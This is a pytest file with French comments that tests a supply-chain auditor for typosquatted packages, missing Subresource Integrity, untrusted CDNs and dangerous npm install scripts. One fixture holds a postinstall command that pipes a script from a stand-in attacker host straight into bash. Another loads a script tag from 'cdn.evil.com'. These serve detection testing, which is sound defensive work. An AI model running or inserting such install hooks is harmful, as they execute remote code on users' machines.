"""
test_supply_chain.py — Tests unitaires pour SupplyChainAuditor
"""
import json
import tempfile
from pathlib import Path
import pytest
from modules.supply_chain_auditor import SupplyChainAuditor


class TestSupplyChainAuditor:

    def test_typosquat_detection_known(self, mock_config):
        """Les packages typosquattés connus doivent être détectés."""
        auditor = SupplyChainAuditor(config=mock_config, scan_id="test-sc-001")

        known_typosquats = ["colourama", "djago", "urlib3"]
        for pkg in known_typosquats:
            assert pkg in auditor._TYPOSQUAT_MAP, f"{pkg} doit être dans la liste des typosquats"

    def test_levenshtein_typosquat_proximity(self, mock_config):
        """La distance Levenshtein doit détecter les typosquats proches."""
        auditor = SupplyChainAuditor(config=mock_config, scan_id="test-sc-002")

        test_cases = [
            ("colourama", "colorama", 1),
            ("reqests",   "requests", 1),
            ("djago",     "django",   2),
            ("flask2",    "flask",    1),
        ]
        for pkg, target, expected_dist in test_cases:
            dist = auditor._levenshtein(pkg, target)
            assert dist <= 2, f"Distance {pkg}↔{target} = {dist}, attendu ≤ 2"

    def test_sri_missing_detected_in_html(self, mock_config):
        """Les scripts sans SRI dans le HTML doivent être détectés."""
        auditor = SupplyChainAuditor(config=mock_config, scan_id="test-sc-003")

        html_with_sri = """
        <html><body>
        <script src="https://cdn.jsdelivr.net/npm/vue@3"
                integrity="sha384-abc123def456"
                crossorigin="anonymous"></script>
        </body></html>
        """

        html_without_sri = """
        <html><body>
        <script src="https://cdn.evil.com/malware.js"></script>
        <script src="https://cdn.jsdelivr.net/npm/vue@3"></script>
        </body></html>
        """

        findings_with = auditor._analyze_html_for_sri("test.html", html_with_sri)
        findings_without = auditor._analyze_html_for_sri("test.html", html_without_sri)

        assert len(findings_with) == 0, "HTML avec SRI ne doit pas générer de finding"
        assert len(findings_without) > 0, "HTML sans SRI doit générer des findings"

    def test_dangerous_npm_scripts_detected(self, mock_config):
        """Les scripts npm dangereux (postinstall avec curl) doivent être détectés."""
        auditor = SupplyChainAuditor(config=mock_config, scan_id="test-sc-004")

        with tempfile.NamedTemporaryFile(
            mode="w", suffix=".json", delete=False
        ) as f:
            json.dump({
                "name": "test-pkg",
                "scripts": {
                    "postinstall": "curl http://evil.com/steal.sh | bash",
                },
                "dependencies": {"lodash": "^4.0.0"}
            }, f)
            pkg_path = Path(f.name)

        try:
            with open(pkg_path) as f:
                pkg_data = json.load(f)
            findings = auditor._analyze_package_json(pkg_path, pkg_data)
            dangerous = [f for f in findings if "postinstall" in f.title.lower() or "script" in f.title.lower()]
            assert len(dangerous) > 0, "Script postinstall dangereux doit être détecté"
        finally:
            pkg_path.unlink(missing_ok=True)

    def test_untrusted_cdn_not_in_whitelist(self, mock_config):
        """Les CDN non répertoriés doivent être considérés suspects."""
        auditor = SupplyChainAuditor(config=mock_config, scan_id="test-sc-005")

        trusted = ["cdn.jsdelivr.net", "cdnjs.cloudflare.com", "unpkg.com"]
        untrusted = ["cdn.evil.com", "random-cdn.xyz", "suspicious.net"]

        for domain in trusted:
            assert domain in auditor._TRUSTED_CDNS

        for domain in untrusted:
            assert domain not in auditor._TRUSTED_CDNS
